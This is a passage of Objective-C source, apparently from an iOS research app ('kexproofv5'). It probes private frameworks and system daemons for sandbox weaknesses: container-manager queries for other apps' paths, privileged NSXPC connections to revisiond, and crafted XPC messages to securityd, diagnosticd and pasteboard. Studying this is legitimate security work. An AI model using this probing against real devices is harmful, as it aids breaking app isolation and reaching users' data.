                                unlink(symTarget.fileSystemRepresentation);
                            }
                            [[NSFileManager defaultManager] removeItemAtURL:stURL error:nil];
                        }
                    }
                    SEL addsSel = NSSelectorFromString(@"additionsWithNames:inNameSpace:error:");
                    if ([allocStore respondsToSelector:addsSel]) {
                        NSError *adErr = nil;
                        NSArray *(*adFn)(id, SEL, NSArray *, NSString *, NSError **) =
                            (NSArray *(*)(id, SEL, NSArray *, NSString *, NSError **))[allocStore methodForSelector:addsSel];
                        NSArray *adds = adFn(allocStore, addsSel, @[@"kp_test", @"kp_add1"], @"com.apple.documentversions", &adErr);
                        [report appendFormat:@"  GS additionsWithNames=%lu err=%@\n",
                         (unsigned long)adds.count, adErr ? adErr.localizedDescription : @"none"];
                    }
                    SEL repUrlSel = NSSelectorFromString(@"URLforReplacingItemWithError:");
                    if ([allocStore respondsToSelector:repUrlSel]) {
                        NSError *ruErr = nil;
                        NSURL *(*ruFn)(id, SEL, NSError **) = (NSURL *(*)(id, SEL, NSError **))[allocStore methodForSelector:repUrlSel];
                        NSURL *repUrl = ruFn(allocStore, repUrlSel, &ruErr);
                        struct stat ruSt = {0};
                        int ruLs = repUrl ? lstat(repUrl.fileSystemRepresentation, &ruSt) : -1;
                        [report appendFormat:@"  GS URLforReplacingItem=%@ ls=%d(m=0%o,uid=%u) err=%@\n",
                         repUrl ? repUrl.path : @"nil", ruLs, (unsigned)ruSt.st_mode, (unsigned)ruSt.st_uid,
                         ruErr ? ruErr.localizedDescription : @"none"];
                        if (repUrl) [[NSFileManager defaultManager] removeItemAtURL:repUrl error:nil];
                    }
                    SEL rmAllSel = NSSelectorFromString(@"removeAllAdditionsForNamespaces:completionHandler:");
                    if ([allocStore respondsToSelector:rmAllSel]) {
                        dispatch_semaphore_t rSem = dispatch_semaphore_create(0);
                        void (*rFn)(id, SEL, NSArray *, void (^)(NSError *)) =
                            (void (*)(id, SEL, NSArray *, void (^)(NSError *)))[allocStore methodForSelector:rmAllSel];
                        rFn(allocStore, rmAllSel, @[@"com.apple.documentversions"], ^(NSError *rErr) {
                            (void)rErr;
                            dispatch_semaphore_signal(rSem);
                        });
                        dispatch_semaphore_wait(rSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                    }
                }
            }
            SEL tmpSel = NSSelectorFromString(@"temporaryStorageForItemAtURL:locatedAtURL:error:");
            if (mgr && [mgr respondsToSelector:tmpSel]) {
                NSError *tmpErr = nil;
                NSURL *tmpDirURL = [NSURL fileURLWithPath:NSTemporaryDirectory() isDirectory:YES];
                id (*tfn)(id, SEL, NSURL *, NSURL *, NSError **) = (id (*)(id, SEL, NSURL *, NSURL *, NSError **))[mgr methodForSelector:tmpSel];
                id tStore = tfn(mgr, tmpSel, probeFile, tmpDirURL, &tmpErr);
                [report appendFormat:@"  GS temporaryStorage(dir)=%@ err=%@\n",
                 tStore ? [tStore description] : @"nil", tmpErr ? tmpErr.localizedDescription : @"none"];
                if (tStore) {
                    SEL rmSel = NSSelectorFromString(@"removeTemporaryStorage:error:");
                    if ([mgr respondsToSelector:rmSel]) {
                        BOOL (*rfn)(id, SEL, id, NSError **) = (BOOL (*)(id, SEL, id, NSError **))[mgr methodForSelector:rmSel];
                        rfn(mgr, rmSel, tStore, nil);
                    }
                }
            }
            SEL deallocSel = NSSelectorFromString(@"deallocateDocumentIDOfItemAtURL:error:");
            if (mgr && [mgr respondsToSelector:deallocSel]) {
                NSError *dErr = nil;
                BOOL (*dfn)(id, SEL, NSURL *, NSError **) = (BOOL (*)(id, SEL, NSURL *, NSError **))[mgr methodForSelector:deallocSel];
                BOOL dOk = dfn(mgr, deallocSel, probeFile, &dErr);
                [report appendFormat:@"  GS deallocateDocID=%@ err=%@\n",
                 dOk ? @"YES" : @"NO", dErr ? dErr.localizedDescription : @"none"];
            }
            SEL listUnderSel = NSSelectorFromString(@"_listAdditionsInNamespace:underPath:error:");
            if (mgr && [mgr respondsToSelector:listUnderSel]) {
                NSError *luErr = nil;
                NSArray *(*lufn)(id, SEL, NSString *, NSString *, NSError **) =
                    (NSArray *(*)(id, SEL, NSString *, NSString *, NSError **))[mgr methodForSelector:listUnderSel];
                NSArray *luArr = lufn(mgr, listUnderSel, @"com.apple.documentversions", NSTemporaryDirectory(), &luErr);
                [report appendFormat:@"  GS listAdditionsUnderTmp=%lu err=%@\n",
                 (unsigned long)luArr.count, luErr ? luErr.localizedDescription : @"none"];
            }
            SEL readCookieSel = NSSelectorFromString(@"readImportCookieDataForVolumeAtURL:handler:");
            if (mgr && [mgr respondsToSelector:readCookieSel]) {
                __block NSString *ckDesc = @"TIMEOUT";
                dispatch_semaphore_t ckSem = dispatch_semaphore_create(0);
                void (*ckFn)(id, SEL, NSURL *, void (^)(NSData *, NSError *)) =
                    (void (*)(id, SEL, NSURL *, void (^)(NSData *, NSError *)))[mgr methodForSelector:readCookieSel];
                ckFn(mgr, readCookieSel, [NSURL fileURLWithPath:NSTemporaryDirectory() isDirectory:YES], ^(NSData *data, NSError *cErr) {
                    ckDesc = [NSString stringWithFormat:@"len=%lu err=%@",
                              (unsigned long)data.length, cErr ? cErr.localizedDescription : @"none"];
                    dispatch_semaphore_signal(ckSem);
                });
                dispatch_semaphore_wait(ckSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                [report appendFormat:@"  GS readImportCookie(tmpVol)=%@\n", ckDesc];
            }
            [[NSFileManager defaultManager] removeItemAtURL:probeFile error:nil];
        }
    }

    void *cmCreate = dlsym(RTLD_DEFAULT, "container_query_create");
    void *cmSetCls = dlsym(RTLD_DEFAULT, "container_query_set_class");
    void *cmSetIds = dlsym(RTLD_DEFAULT, "container_query_set_identifiers");
    void *cmSetFlags = dlsym(RTLD_DEFAULT, "container_query_operation_set_flags");
    void *cmGetSingle = dlsym(RTLD_DEFAULT, "container_query_get_single_result");
    void *cmGetLastErr = dlsym(RTLD_DEFAULT, "container_query_get_last_error");
    void *cmErrDesc = dlsym(RTLD_DEFAULT, "container_error_copy_unlocalized_description");
    void *cmFree = dlsym(RTLD_DEFAULT, "container_query_free");
    void *cmGetPath = dlsym(RTLD_DEFAULT, "container_get_path");
    void *cmGetIdent = dlsym(RTLD_DEFAULT, "container_get_identifier");
    void *cmGetClass = dlsym(RTLD_DEFAULT, "container_get_class");
    void *cmGetUid = dlsym(RTLD_DEFAULT, "container_get_uid");
    void *cmIsTransient = dlsym(RTLD_DEFAULT, "container_is_transient");
    [report appendFormat:@"  libsystem_containermanager: create=%p setIds=%p flags=%p lastErr=%p getPath=%p\n",
     cmCreate, cmSetIds, cmSetFlags, cmGetLastErr, cmGetPath];
    if (cmCreate && cmGetSingle && cmFree) {
        typedef void *(*KPCMCreateFn)(uint64_t classId, uint64_t flags, void *persona);
        typedef void (*KPCMSetClassFn)(void *q, uint64_t classId);
        typedef void (*KPCMSetIdsFn)(void *q, xpc_object_t ids);
        typedef void (*KPCMSetFlagsFn)(void *q, uint64_t flags);
        typedef void *(*KPCMGetSingleFn)(void *q);
        typedef void *(*KPCMGetLastErrFn)(void *q);
        typedef char *(*KPCMErrDescFn)(void *err);
        typedef void (*KPCMFreeFn)(void *q);
        typedef const char *(*KPCMGetStrFn)(void *c);
        typedef uint64_t (*KPCMGetU64Fn)(void *c);
        typedef bool (*KPCMGetBoolFn)(void *c);
        typedef xpc_object_t (*KPXPCArrayCreateFn)(const void *objects, size_t count);
        typedef void (*KPXPCArrayAppendFn)(xpc_object_t xarray, xpc_object_t value);
        typedef xpc_object_t (*KPXPCStringCreateFn)(const char *string);

        KPXPCArrayCreateFn xArrCreate = (KPXPCArrayCreateFn)dlsym(RTLD_DEFAULT, "xpc_array_create");
        KPXPCArrayAppendFn xArrAppend = (KPXPCArrayAppendFn)dlsym(RTLD_DEFAULT, "xpc_array_append_value");
        KPXPCStringCreateFn xStrCreate = (KPXPCStringCreateFn)dlsym(RTLD_DEFAULT, "xpc_string_create");

        uint64_t flagTests[] = { 0x1, 0x2, 0x3, 0x100000000ULL };
        for (size_t fi = 0; fi < sizeof(flagTests) / sizeof(flagTests[0]); fi++) {
            void *qObj = ((KPCMCreateFn)cmCreate)(2, 0, NULL);
            if (!qObj) continue;
            if (cmSetCls) ((KPCMSetClassFn)cmSetCls)(qObj, 2);
            if (cmSetFlags) ((KPCMSetFlagsFn)cmSetFlags)(qObj, flagTests[fi]);
            if (cmSetIds && xArrCreate && xArrAppend && xStrCreate) {
                xpc_object_t sObj = xStrCreate("com.stealth.kexproofv5.ZK3K3TZ6JR");
                xpc_object_t arr = xArrCreate(NULL, 0);
                if (arr && sObj) {
                    xArrAppend(arr, sObj);
                    ((KPCMSetIdsFn)cmSetIds)(qObj, arr);
                }
            }
            void *res = ((KPCMGetSingleFn)cmGetSingle)(qObj);
            const char *cpath = (res && cmGetPath) ? ((KPCMGetStrFn)cmGetPath)(res) : NULL;
            const char *cident = (res && cmGetIdent) ? ((KPCMGetStrFn)cmGetIdent)(res) : NULL;
            uint64_t ccls = (res && cmGetClass) ? ((KPCMGetU64Fn)cmGetClass)(res) : 0;
            uint64_t cuid = (res && cmGetUid) ? ((KPCMGetU64Fn)cmGetUid)(res) : 0;
            bool ctrans = (res && cmIsTransient) ? ((KPCMGetBoolFn)cmIsTransient)(res) : false;
            void *qErr = cmGetLastErr ? ((KPCMGetLastErrFn)cmGetLastErr)(qObj) : NULL;
            char *errStr = (qErr && cmErrDesc) ? ((KPCMErrDescFn)cmErrDesc)(qErr) : NULL;
            [report appendFormat:@"  container_query(c=2,flags=0x%llx) res=%p id=%s cls=%llu uid=%llu trans=%d path=%s err=%s\n",
             (unsigned long long)flagTests[fi], res, cident ?: "<nil>",
             (unsigned long long)ccls, (unsigned long long)cuid, (int)ctrans,
             cpath ?: "<nil>", errStr ?: "<none>"];
            if (errStr) free(errStr);
            ((KPCMFreeFn)cmFree)(qObj);
        }

        const char *otherIds[] = { "com.apple.Preferences", "com.apple.mobilesafari" };
        for (size_t oi = 0; oi < sizeof(otherIds) / sizeof(otherIds[0]); oi++) {
            void *qObj = ((KPCMCreateFn)cmCreate)(2, 0, NULL);
            if (!qObj) continue;
            if (cmSetCls) ((KPCMSetClassFn)cmSetCls)(qObj, 2);
            if (cmSetFlags) ((KPCMSetFlagsFn)cmSetFlags)(qObj, 0x3);
            if (cmSetIds && xArrCreate && xArrAppend && xStrCreate) {
                xpc_object_t sObj = xStrCreate(otherIds[oi]);
                xpc_object_t arr = xArrCreate(NULL, 0);
                if (arr && sObj) {
                    xArrAppend(arr, sObj);
                    ((KPCMSetIdsFn)cmSetIds)(qObj, arr);
                }
            }
            void *res = ((KPCMGetSingleFn)cmGetSingle)(qObj);
            const char *cpath = (res && cmGetPath) ? ((KPCMGetStrFn)cmGetPath)(res) : NULL;
            void *qErr = cmGetLastErr ? ((KPCMGetLastErrFn)cmGetLastErr)(qObj) : NULL;
            char *errStr = (qErr && cmErrDesc) ? ((KPCMErrDescFn)cmErrDesc)(qErr) : NULL;
            [report appendFormat:@"  container_query(other=%s) res=%p path=%s err=%s\n",
             otherIds[oi], res, cpath ?: "<nil>", errStr ?: "<none>"];
            if (errStr) free(errStr);
            ((KPCMFreeFn)cmFree)(qObj);
        }

        // Sweep container classes 1..14 with include-path flag (0x100000000)
        NSMutableArray<NSString *> *clsHits = [NSMutableArray array];
        for (uint64_t clsId = 1; clsId <= 14; clsId++) {
            void *qObj = ((KPCMCreateFn)cmCreate)(clsId, 0, NULL);
            if (!qObj) continue;
            if (cmSetCls) ((KPCMSetClassFn)cmSetCls)(qObj, clsId);
            if (cmSetFlags) ((KPCMSetFlagsFn)cmSetFlags)(qObj, 0x100000000ULL);
            void *res = ((KPCMGetSingleFn)cmGetSingle)(qObj);
            if (res) {
                const char *cp = cmGetPath ? ((KPCMGetStrFn)cmGetPath)(res) : NULL;
                const char *ci = cmGetIdent ? ((KPCMGetStrFn)cmGetIdent)(res) : NULL;
                [clsHits addObject:[NSString stringWithFormat:@"%llu(id=%s,path=%s)", clsId, ci ?: "?", cp ?: "nil"]];
            } else {
                void *qe = cmGetLastErr ? ((KPCMGetLastErrFn)cmGetLastErr)(qObj) : NULL;
                char *es = (qe && cmErrDesc) ? ((KPCMErrDescFn)cmErrDesc)(qe) : NULL;
                if (es && strstr(es, "NOT_ENTITLED") == NULL) {
                    [clsHits addObject:[NSString stringWithFormat:@"%llu(err=%s)", clsId, es]];
                }
                if (es) free(es);
            }
            ((KPCMFreeFn)cmFree)(qObj);
        }
        [report appendFormat:@"  container_classes(1..14): [%@]\n",
         clsHits.count ? [clsHits componentsJoinedByString:@"; "] : @"all_unentitled_or_empty"];
    }

    // CoreMedia / MediaToolbox / MobileAsset symbol & class introspection for sb=0 XPC schemas
    void *cmFw = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_LAZY);
    void *mtFw = dlopen("/System/Library/Frameworks/MediaToolbox.framework/MediaToolbox", RTLD_LAZY);
    void *maFw = dlopen("/System/Library/PrivateFrameworks/MobileAsset.framework/MobileAsset", RTLD_LAZY);
    void *figCreate = cmFw ? dlsym(cmFw, "FigByteStreamCreateRemote") : NULL;
    void *figXpc = mtFw ? dlsym(mtFw, "FigByteStreamFactoryCreateRemote") : NULL;
    void *figRemoteClient = cmFw ? dlsym(cmFw, "FigXPCRemoteClientCreate") : NULL;
    void *figRemoteSender = cmFw ? dlsym(cmFw, "FigRemoteOperationSenderCreate") : NULL;
    void *figRemoteSenderMt = mtFw ? dlsym(mtFw, "FigRemoteOperationSenderCreate") : NULL;
    Class maCls = NSClassFromString(@"MAAsset");
    unsigned int maCnt = 0;
    const char **maClasses = (maFw && maCls) ? objc_copyClassNamesForImage(class_getImageName(maCls), &maCnt) : NULL;
    NSMutableArray<NSString *> *maSample = [NSMutableArray array];
    if (maClasses) {
        for (unsigned int i = 0; i < maCnt && i < 8; i++) {
            [maSample addObject:[NSString stringWithUTF8String:maClasses[i]]];
        }
        free(maClasses);
    }
    (void)figCreate;
    (void)figXpc;
    Class cmCls = NSClassFromString(@"FigFlatToNSDictionaryWrapper") ?: NSClassFromString(@"FigCaptureSourceFormat");
    unsigned int cmCnt = 0;
    const char **cmClasses = (cmFw && cmCls) ? objc_copyClassNamesForImage(class_getImageName(cmCls), &cmCnt) : NULL;
    NSArray<NSString *> *cmHits = @[];
    if (cmClasses) {
        NSMutableArray<NSString *> *cmFound = [NSMutableArray array];
        for (unsigned int i = 0; i < cmCnt; i++) {
            const char *cn = cmClasses[i];
            if (strstr(cn, "ByteStream") || strstr(cn, "XPC") || strstr(cn, "Remote") || strstr(cn, "Playback") || strstr(cn, "ProcessState")) {
                if (cmFound.count < 16) [cmFound addObject:[NSString stringWithUTF8String:cn]];
            }
        }
        cmHits = cmFound;
        free(cmClasses);
    }
    NSMutableArray<NSString *> *mtHits = [NSMutableArray array];
    Class mtCls = NSClassFromString(@"FigSubtitleCALayer") ?: NSClassFromString(@"FigVideoLayer");
    unsigned int mtCnt = 0;
    const char **mtClasses = (mtFw && mtCls) ? objc_copyClassNamesForImage(class_getImageName(mtCls), &mtCnt) : NULL;
    if (mtClasses) {
        for (unsigned int i = 0; i < mtCnt; i++) {
            const char *cn = mtClasses[i];
            if (strstr(cn, "ByteStream") || strstr(cn, "Playback") || strstr(cn, "ProcessState") || strstr(cn, "Remote")) {
                if (mtHits.count < 12) [mtHits addObject:[NSString stringWithUTF8String:cn]];
            }
        }
        free(mtClasses);
    }
    [report appendFormat:@"  sb=0 Frameworks: CoreMedia=%p(cls=%u bs=%p/%p remote=%p/%p hits=[%@]) MediaToolbox=%p(cls=%u sender=%p hits=[%@]) MobileAsset=%p(classes=%u:[%@])\n",
     cmFw, cmCnt, figCreate, figXpc, figRemoteClient, figRemoteSender, [cmHits componentsJoinedByString:@","],
     mtFw, mtCnt, figRemoteSenderMt, [mtHits componentsJoinedByString:@","],
     maFw, maCnt, [maSample componentsJoinedByString:@","]];
    Class figNsxpcCls = NSClassFromString(@"FigNSXPCConnection");
    if (figNsxpcCls) {
        unsigned int fnCnt = 0;
        Method *fnM = class_copyMethodList(figNsxpcCls, &fnCnt);
        NSMutableArray<NSString *> *fnNames = [NSMutableArray array];
        if (fnM) {
            for (unsigned int fi = 0; fi < fnCnt && fi < 16; fi++) {
                [fnNames addObject:NSStringFromSelector(method_getName(fnM[fi]))];
            }
            free(fnM);
        }
        [report appendFormat:@"  FigNSXPCConnection(%u): [%@]\n", fnCnt, [fnNames componentsJoinedByString:@", "]];
    }

    // QuartzCore / MediaRemote / sb=0 daemon schema probes
    void *mrFw = dlopen("/System/Library/PrivateFrameworks/MediaRemote.framework/MediaRemote", RTLD_LAZY);
    Class caCtxCls = NSClassFromString(@"CAContext");
    if (caCtxCls) {
        unsigned int caCnt = 0;
        Method *caM = class_copyMethodList(object_getClass(caCtxCls), &caCnt);
        NSMutableArray<NSString *> *caNames = [NSMutableArray array];
        if (caM) {
            for (unsigned int ci = 0; ci < caCnt && ci < 12; ci++) {
                [caNames addObject:NSStringFromSelector(method_getName(caM[ci]))];
            }
            free(caM);
        }
        [report appendFormat:@"  CAContext+(CARenderServer): [%@]\n", [caNames componentsJoinedByString:@", "]];
    }
    if (mrFw) {
        void *mrLocalOrigin = dlsym(mrFw, "MRMediaRemoteGetLocalOrigin");
        void *mrCopyInfo = dlsym(mrFw, "MRMediaRemoteGetNowPlayingInfo");
        [report appendFormat:@"  MediaRemote.framework: LOADED (localOrigin=%p nowPlaying=%p)\n", mrLocalOrigin, mrCopyInfo];
    }
    if (xpc->dictSetString && xpc->dictSetInt64) {
        struct { const char *svc; const char *key; const char *val; const char *key2; int64_t val2; } sb0Probes[] = {
            { "com.apple.diagnosticd", "action", "ping", "pid", (int64_t)getpid() },
            { "com.apple.CARenderServer", "command", "ping", "version", 1 },
            { "com.apple.mediaremoted.xpc", "MRXPC_MESSAGE_ID_KEY", "ping", "MRXPC_CLIENT_PID_KEY", (int64_t)getpid() },
            { "com.apple.pasteboard.pasted", "command", "info", "generation", 0 },
            { "com.apple.lsd.mapdb", "operation", "status", "version", 1 }
        };
        NSMutableArray<NSString *> *sb0Out = [NSMutableArray array];
        for (size_t si = 0; si < sizeof(sb0Probes) / sizeof(sb0Probes[0]); si++) {
            xpc_object_t dm = xpc->dictCreate(NULL, NULL, 0);
            xpc->dictSetString(dm, sb0Probes[si].key, sb0Probes[si].val);
            xpc->dictSetInt64(dm, sb0Probes[si].key2, sb0Probes[si].val2);
            NSString *dRep = [self sendDict:dm toService:sb0Probes[si].svc timeoutMs:600 api:xpc];
            [sb0Out addObject:[NSString stringWithFormat:@"%s=%@", sb0Probes[si].svc + 10, dRep]];
        }
        [report appendFormat:@"  sb=0 schemaProbes: [%@]\n", [sb0Out componentsJoinedByString:@" | "]];
    }

    // Security.framework keychain baseline + securityd schema probe
    NSDictionary *kcQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: @"com.stealth.kexproofv5.probe",
        (__bridge id)kSecReturnData: @NO,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitOne
    };
    CFTypeRef kcRes = NULL;
    OSStatus kcSt = SecItemCopyMatching((__bridge CFDictionaryRef)kcQuery, &kcRes);
    if (kcRes) CFRelease(kcRes);
    [report appendFormat:@"  SecItemCopyMatching(probe): status=%d\n", (int)kcSt];
    if (xpc->dictSetString) {
        xpc_object_t secMsg = xpc->dictCreate(NULL, NULL, 0);
        xpc->dictSetString(secMsg, "operation", "SecItemCopyMatching");
        [report appendFormat:@"  securityd [operation=SecItemCopyMatching] -> %@\n",
         [self sendDict:secMsg toService:"com.apple.securityd" timeoutMs:1000 api:xpc]];
    }

    // Inspect MAAssetQuery methods & run a benign query against com.apple.mobileassetd
    Class maQueryCls = NSClassFromString(@"MAAssetQuery");
    if (maQueryCls) {
        unsigned int mqCnt = 0;
        Method *mqMethods = class_copyMethodList(maQueryCls, &mqCnt);
        NSMutableArray<NSString *> *mqNames = [NSMutableArray array];
        if (mqMethods) {
            for (unsigned int qi = 0; qi < mqCnt && qi < 12; qi++) {
                [mqNames addObject:NSStringFromSelector(method_getName(mqMethods[qi]))];
            }
            free(mqMethods);
        }
        [report appendFormat:@"  MAAssetQuery methods(%u): [%@]\n", mqCnt, [mqNames componentsJoinedByString:@", "]];
        SEL initTypeSel = NSSelectorFromString(@"initWithType:");
        SEL queryMetaSel = NSSelectorFromString(@"queryMetaData:");
        if ([maQueryCls instancesRespondToSelector:initTypeSel] && [maQueryCls instancesRespondToSelector:queryMetaSel]) {
            id qInst = [maQueryCls alloc];
            id (*initFn)(id, SEL, NSString *) = (id (*)(id, SEL, NSString *))[qInst methodForSelector:initTypeSel];
            qInst = initFn(qInst, initTypeSel, @"com.apple.MobileAsset.Font7");
            if (qInst) {
                __block NSString *maRes = @"TIMEOUT";
                dispatch_semaphore_t maSem = dispatch_semaphore_create(0);
                void (*qFn)(id, SEL, void (^)(NSInteger)) = (void (*)(id, SEL, void (^)(NSInteger)))[qInst methodForSelector:queryMetaSel];
                qFn(qInst, queryMetaSel, ^(NSInteger result) {
                    NSArray *results = nil;
                    @try { results = [qInst valueForKey:@"results"]; } @catch (NSException *e) { (void)e; }
                    id firstAsset = results.firstObject;
                    NSString *aid = nil;
                    NSURL *aloc = nil;
                    NSDictionary *attrs = nil;
                    NSNumber *stVal = nil;
                    if (firstAsset) {
                        @try { aid = [firstAsset valueForKey:@"assetId"]; } @catch (NSException *e) { (void)e; }
                        @try { aloc = [firstAsset valueForKey:@"localURL"]; } @catch (NSException *e) { (void)e; }
                        @try { attrs = [firstAsset valueForKey:@"attributes"]; } @catch (NSException *e) { (void)e; }
                        @try { stVal = [firstAsset valueForKey:@"state"]; } @catch (NSException *e) { (void)e; }
                    }
                    NSArray *kSample = attrs ? [[attrs allKeys] subarrayWithRange:NSMakeRange(0, MIN(attrs.count, (NSUInteger)8))] : @[];
                    maRes = [NSString stringWithFormat:@"res=%ld count=%lu firstId=%@ state=%@ url=%@ keys=[%@]",
                             (long)result, (unsigned long)results.count,
                             aid ?: @"nil", stVal ?: @"?", aloc ? aloc.path : @"nil",
                             [kSample componentsJoinedByString:@","]];
                    dispatch_semaphore_signal(maSem);
                });
                dispatch_semaphore_wait(maSem, dispatch_time(DISPATCH_TIME_NOW, 1500 * NSEC_PER_MSEC));
                [report appendFormat:@"  MAAssetQuery(Font7): %@\n", maRes];
            }
        }
    }

    Class lsWsCls = NSClassFromString(@"LSApplicationWorkspace");
    if (lsWsCls) {
        SEL defSel = NSSelectorFromString(@"defaultWorkspace");
        id ws = [lsWsCls respondsToSelector:defSel] ? ((id (*)(id, SEL))[lsWsCls methodForSelector:defSel])(lsWsCls, defSel) : nil;
        SEL allSel = NSSelectorFromString(@"allApplications");
        SEL instSel = NSSelectorFromString(@"applicationIsInstalled:");
        NSArray *apps = (ws && [ws respondsToSelector:allSel]) ? ((NSArray *(*)(id, SEL))[ws methodForSelector:allSel])(ws, allSel) : nil;
        BOOL prefInst = (ws && [ws respondsToSelector:instSel]) ? ((BOOL (*)(id, SEL, NSString *))[ws methodForSelector:instSel])(ws, instSel, @"com.apple.Preferences") : NO;
        [report appendFormat:@"  LSApplicationWorkspace(lsd.mapdb): apps=%lu prefInstalled=%d\n",
         (unsigned long)apps.count, (int)prefInst];
    }

    Class mcmAppCls = NSClassFromString(@"MCMAppDataContainer");
    if (mcmAppCls) {
        unsigned int mcCnt = 0;
        Method *mcMethods = class_copyMethodList(object_getClass(mcmAppCls), &mcCnt);
        NSMutableArray<NSString *> *mcNames = [NSMutableArray array];
        if (mcMethods) {
            for (unsigned int i = 0; i < mcCnt && i < 12; i++) {
                [mcNames addObject:NSStringFromSelector(method_getName(mcMethods[i]))];
            }
            free(mcMethods);
        }
        [report appendFormat:@"  MCMAppDataContainer+(%u): [%@]\n", mcCnt, [mcNames componentsJoinedByString:@", "]];
        SEL selfSel = NSSelectorFromString(@"containerWithIdentifier:error:");
        if ([mcmAppCls respondsToSelector:selfSel]) {
            NSError *mcmErr = nil;
            id (*mfn)(id, SEL, NSString *, NSError **) =
                (id (*)(id, SEL, NSString *, NSError **))[mcmAppCls methodForSelector:selfSel];
            id cObj = mfn(mcmAppCls, selfSel, @"com.stealth.kexproofv5.ZK3K3TZ6JR", &mcmErr);
            [report appendFormat:@"  MCMAppDataContainer(self): obj=%@ err=%@\n",
             cObj ? [cObj description] : @"nil", mcmErr ? mcmErr.localizedDescription : @"none"];
        }
    }

    Class nxCls = NSClassFromString(@"NSXPCConnection");
    Class ifaceCls = NSClassFromString(@"NSXPCInterface");
    Protocol *gsProto = NSProtocolFromString(@"GSProtocol") ?: NSProtocolFromString(@"GSDaemonProtocol");
    if (nxCls && ifaceCls) {
        Class docIdClsDbg = NSClassFromString(@"GSDocumentIdentifier");
        if (docIdClsDbg) {
            unsigned int diCnt = 0;
            Method *diM = class_copyMethodList(docIdClsDbg, &diCnt);
            NSMutableArray<NSString *> *diNames = [NSMutableArray array];
            if (diM) {
                for (unsigned int di = 0; di < diCnt && di < 16; di++) {
                    [diNames addObject:NSStringFromSelector(method_getName(diM[di]))];
                }
                free(diM);
            }
            SEL secCodSel = NSSelectorFromString(@"supportsSecureCoding");
            BOOL sc = [docIdClsDbg respondsToSelector:secCodSel] ? ((BOOL (*)(id, SEL))[docIdClsDbg methodForSelector:secCodSel])(docIdClsDbg, secCodSel) : NO;
            [report appendFormat:@"  GSDocumentIdentifier(secure=%d,%u): [%@]\n", (int)sc, diCnt, [diNames componentsJoinedByString:@", "]];
        }
        for (NSNumber *opt in @[@0, @4096 /* NSXPCConnectionPrivileged */]) {
            id nx = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:opt.unsignedIntegerValue];
            id iface = [ifaceCls interfaceWithProtocol:gsProto ?: @protocol(NSObject)];
            [nx setRemoteObjectInterface:iface];

            __block NSString *nxStatus = @"LIVE";
            __block NSString *lastErrStr = @"none";
            dispatch_semaphore_t nxSem = dispatch_semaphore_create(0);
            [nx setInterruptionHandler:^{ nxStatus = @"INTERRUPTED"; dispatch_semaphore_signal(nxSem); }];
            [nx setInvalidationHandler:^{ nxStatus = @"INVALIDATED"; dispatch_semaphore_signal(nxSem); }];
            [nx resume];
            id proxy = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                lastErrStr = [NSString stringWithFormat:@"%@:%ld(%@)", err.domain, (long)err.code, err.localizedDescription];
                nxStatus = [NSString stringWithFormat:@"ERR(%@:%ld)", err.domain, (long)err.code];
                dispatch_semaphore_signal(nxSem);
            }];
            if (gsProto && proxy) {
                if (opt.unsignedIntegerValue == 0) {
                    SEL chkSel = NSSelectorFromString(@"checkItemAtURLValidInsidePermanentStorage:reply:");
                    struct objc_method_description md = protocol_getMethodDescription(gsProto, chkSel, YES, YES);
                    if (md.name != NULL) {
                        NSURL *selfTmp = [NSURL fileURLWithPath:NSTemporaryDirectory()];
                        __block NSString *chkRes = @"WAIT";
                        dispatch_semaphore_t cSem = dispatch_semaphore_create(0);
                        void (*chkFn)(id, SEL, NSURL *, void (^)(BOOL, NSError *)) =
                            (void (*)(id, SEL, NSURL *, void (^)(BOOL, NSError *)))[proxy methodForSelector:chkSel];
                        if (chkFn) {
                            chkFn(proxy, chkSel, selfTmp, ^(BOOL ok, NSError *cErr) {
                                chkRes = [NSString stringWithFormat:@"ok=%d err=%@", (int)ok, cErr ? cErr.localizedDescription : @"none"];
                                dispatch_semaphore_signal(cSem);
                            });
                            dispatch_semaphore_wait(cSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                        }
                        [report appendFormat:@"  NSXPC GSProtocol checkItemValid(tmp): %@ (types=%s)\n", chkRes, md.types ?: "?"];
                    }
                }

                // Direct GSProtocol NSXPC RPCs on permanent-storage-backed file handle for both opt=0 and opt=4096
                [[NSFileManager defaultManager] createDirectoryAtPath:NSTemporaryDirectory() withIntermediateDirectories:YES attributes:nil error:nil];
                NSString *cacheDir = NSSearchPathForDirectoriesInDomains(NSCachesDirectory, NSUserDomainMask, YES).firstObject ?: NSTemporaryDirectory();
                [[NSFileManager defaultManager] createDirectoryAtPath:cacheDir withIntermediateDirectories:YES attributes:nil error:nil];
                NSString *xpcProbePath = [cacheDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_gs_xpc_probe_%d.txt", getpid()]];
                NSError *xpcWriteErr = nil;
                BOOL xpcWrote = [@"gs_xpc_probe" writeToFile:xpcProbePath atomically:YES encoding:NSUTF8StringEncoding error:&xpcWriteErr];
                NSURL *xpcURL = [NSURL fileURLWithPath:xpcProbePath];
                uint64_t xpcDocId = 0;
                id xpcStore = nil;
                Class gsMgrCls2 = NSClassFromString(@"GSStorageManager");
                SEL mgrSel2 = NSSelectorFromString(@"manager");
                SEL permSel2 = NSSelectorFromString(@"permanentStorageForItemAtURL:allocateIfNone:error:");
                if (gsMgrCls2 && [gsMgrCls2 respondsToSelector:mgrSel2]) {
                    id mgr2 = ((id (*)(id, SEL))[gsMgrCls2 methodForSelector:mgrSel2])(gsMgrCls2, mgrSel2);
                    if (mgr2 && [mgr2 respondsToSelector:permSel2]) {
                        xpcStore = ((id (*)(id, SEL, NSURL *, BOOL, NSError **))[mgr2 methodForSelector:permSel2])(mgr2, permSel2, xpcURL, YES, nil);
                        if (xpcStore) {
                            NSString *sd = [xpcStore description];
                            NSRange dr = [sd rangeOfString:@"docid:"];
                            if (dr.location != NSNotFound) {
                                xpcDocId = (uint64_t)strtoull(sd.UTF8String + dr.location + dr.length, NULL, 10);
                            }
                        }
                    }
                    if (opt.unsignedIntegerValue == 0) {
